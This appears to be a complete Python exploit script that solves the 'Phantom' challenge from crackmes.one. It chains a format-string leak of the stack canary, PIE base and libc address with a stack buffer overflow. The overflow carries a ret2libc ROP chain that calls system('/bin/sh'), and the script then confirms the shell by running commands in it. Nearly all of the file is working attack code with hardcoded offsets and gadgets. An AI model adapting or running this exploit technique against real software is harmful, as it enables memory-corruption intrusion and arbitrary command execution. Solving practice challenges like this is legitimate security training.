#!/usr/bin/env python3
# ROP ret2libc exploit -- iojaiustin's "Phantom" (crackmes.one 6b11c7cfc0ad374eab081dd2)
# Format-string infoleak (menu 2: printf of user buffer) leaks stack canary, PIE base and a
# libc pointer; stack buffer overflow (menu 1: read(0,buf[0x50],0x100)) builds a ret2libc ROP
# chain (pop rdi; ret gadget @ 'gadgets') -> system("/bin/sh").
import sys, os, struct, subprocess, re, select, time
BIN  = sys.argv[1] if len(sys.argv) > 1 else "./phantom"
LIBC = "/lib/x86_64-linux-gnu/libc.so.6"
def p64(x): return struct.pack("<Q", x)
def off(n):
    out = subprocess.check_output(["readelf","-sW","--dyn-syms",LIBC]).decode()
    for l in out.splitlines():
        p=l.split()
        if len(p)>=8 and (p[-1]==n or p[-1].startswith(n+"@")) and 'FUNC' in l and int(p[1],16):
            return int(p[1],16)
SYSTEM_OFF = off("system")
BINSH_OFF  = open(LIBC,"rb").read().find(b"/bin/sh\x00")
LEAK21_OFF = 0x29ca8  # where %21$p points inside libc for this libc build

p = subprocess.Popen([BIN], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
def rd(marker, t=3.0):
    buf=b""; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([p.stdout],[],[],0.2)
        if r:
            d=os.read(p.stdout.fileno(),4096)
            if not d: break
            buf+=d
            if marker in buf: break
    return buf
def w(b): p.stdin.write(b); p.stdin.flush()

rd(b"> ")
w(b"2\n"); rd(b"tag: "); w(b"%11$p.%13$p.%21$p\n")
out = rd(b"Frequency clear")
m = re.search(rb"Scanning:\s*([0-9a-fx]+)\.([0-9a-fx]+)\.([0-9a-fx]+)", out)
canary    = int(m.group(1),16)
pie_base  = int(m.group(2),16) - 0x1442
libc_base = int(m.group(3),16) - LEAK21_OFF
print("[*] canary    =", hex(canary))
print("[*] pie base  =", hex(pie_base))
print("[*] libc base =", hex(libc_base))
pop_rdi = pie_base + 0x1199
ret     = pie_base + 0x119a
system  = libc_base + SYSTEM_OFF
binsh   = libc_base + BINSH_OFF
rd(b"> ")
w(b"1\n"); rd(b"report: ")
payload = b"A"*0x48 + p64(canary) + p64(0xdead) + p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system)
w(payload)
time.sleep(0.3)
w(b"3\n")            # leave console -> console returns -> ROP fires -> shell
time.sleep(0.3)
w(b"echo SH_OK_$((6*7))_$(id -un)\n")
time.sleep(0.4)
w(b"exit\n")
res = rd(b"__never__", 2.0).decode(errors="replace")
mm = re.search(r"SH_OK_42_(\w+)", res)
if mm:
    print("[+] shell confirmed, whoami=", mm.group(1))
    print("SOLVED")
    sys.exit(0)
print("[-] tail:", repr(res[-150:])); print("FAILED"); sys.exit(1)
